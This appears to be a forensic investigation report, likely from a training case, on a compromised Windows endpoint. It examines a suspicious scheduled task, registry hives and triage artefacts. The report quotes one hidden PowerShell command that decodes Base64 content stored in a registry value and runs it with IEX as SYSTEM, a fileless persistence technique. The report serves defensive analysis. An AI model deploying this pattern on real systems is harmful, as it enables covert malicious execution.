# Endpoint Investigation

## Objective

Examine the Windows endpoint evidence from CLIENT2 to identify activity associated with the suspicious download, including file execution, persistence mechanisms and changes to the system.

## Evidence examined

The supplied `Triage.7z` archive was extracted into a separate working directory. The original archive was kept separately from the extracted analysis copy.

The extracted Windows triage collection contains:

- The NTFS Master File Table (`$MFT`)
- Machine registry hives, including `SYSTEM`, `SOFTWARE`, `SAM` and `SECURITY`
- User registry hives for Alice and other local profiles
- Windows Event Logs, including PowerShell, Sysmon, Security and Task Scheduler logs
- Scheduled task definitions under `Windows/System32/Tasks`

These artefacts provide sources for examining execution, persistence and host activity.

## Examination performed

### Scheduled task review

A scheduled task named `Updater` was located in the extracted Windows task directory and its XML definition was examined.

The task records:

- **Author:** `BCS\alice`
- **Registration time:** `2024-08-30T16:01:14`
- **Logon trigger:** `2024-08-30T16:01:00`
- **Execution context:** Local System, represented by SID `S-1-5-18`
- **Action:** Launches PowerShell in a hidden, non-interactive session

The task action contains the following command:

```powershell
powershell -NonI -W hidden -c "IEX ([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String((gp HKLM:\Software\Microsoft\Network debug).debug)))"
```

The command attempts to read the `debug` value from `HKLM\Software\Microsoft\Network`, Base64-decode its contents, interpret the result as Unicode text and execute it using PowerShell's `IEX` expression.

This is a suspicious execution pattern because the task retrieves executable content from the registry rather than referencing a conventional script file. The task is configured to run as Local System, making the persistence mechanism significant.

### Registry examination

The SOFTWARE hive was examined and the `Microsoft\Network` key was exported for review.

The examined export contained a `Media` subkey, but the expected `debug` value was not present. The command in the scheduled task therefore identifies a registry location requiring further investigation, but the payload itself has not been recovered from the hive examined so far.

The absence of the value in this export does not establish that it never existed. The available hive state, transaction logs and any other relevant registry evidence would need to be assessed before drawing that conclusion.

### File system artefacts

The extracted collection includes an `$MFT` file. Its presence was confirmed, but detailed parsing and correlation with the suspicious download have not yet been completed.

The available collection was also checked for USN Journal data. A usable journal stream has not yet been located or validated, so no file creation, rename or deletion sequence is attributed to the journal at this stage.

## Velociraptor examination

A remapped Velociraptor client was configured against the extracted Windows triage directory. The client connected to the local Velociraptor server and appeared as a Windows client.

The mapped filesystem did not expose the expected directory contents in the Velociraptor interface. As a result, successful artifact collection from this remapped client could not be confirmed. The scheduled task and registry findings documented above were examined directly from the extracted evidence, not obtained from a successful Velociraptor hunt.

## Current assessment

The `Updater` scheduled task is a confirmed persistence-related artefact in the supplied triage collection. Its hidden PowerShell action attempts to retrieve and execute content stored in a machine-wide registry value.

The payload has not been recovered from the SOFTWARE hive export examined. The relationship between this task and the suspicious `update.exe.hta` download also remains to be established through further endpoint artefact analysis and correlation with the network and SIEM findings.

## Outstanding examination

- Parse the MFT and search for relevant file paths and timestamps.
- Continue examining scheduled tasks and startup locations for related persistence.
- Review relevant PowerShell, Sysmon, Security and Task Scheduler event logs.
- Determine whether the registry value can be recovered from another hive state or supporting registry data.
- Locate and validate USN Journal data before using it to reconstruct file activity.
- Correlate endpoint timestamps and artefacts with the PCAP and SIEM findings.

## Limitations and evidence handling

The Velociraptor client connection was successful, but mapped filesystem browsing and artifact collection were not validated. No Velociraptor hunt results are claimed in this report.

Analysis was performed against extracted working copies. The original triage archive was kept separate. Only sanitised investigative notes and supporting material are published; original case evidence is not redistributed in this repository.
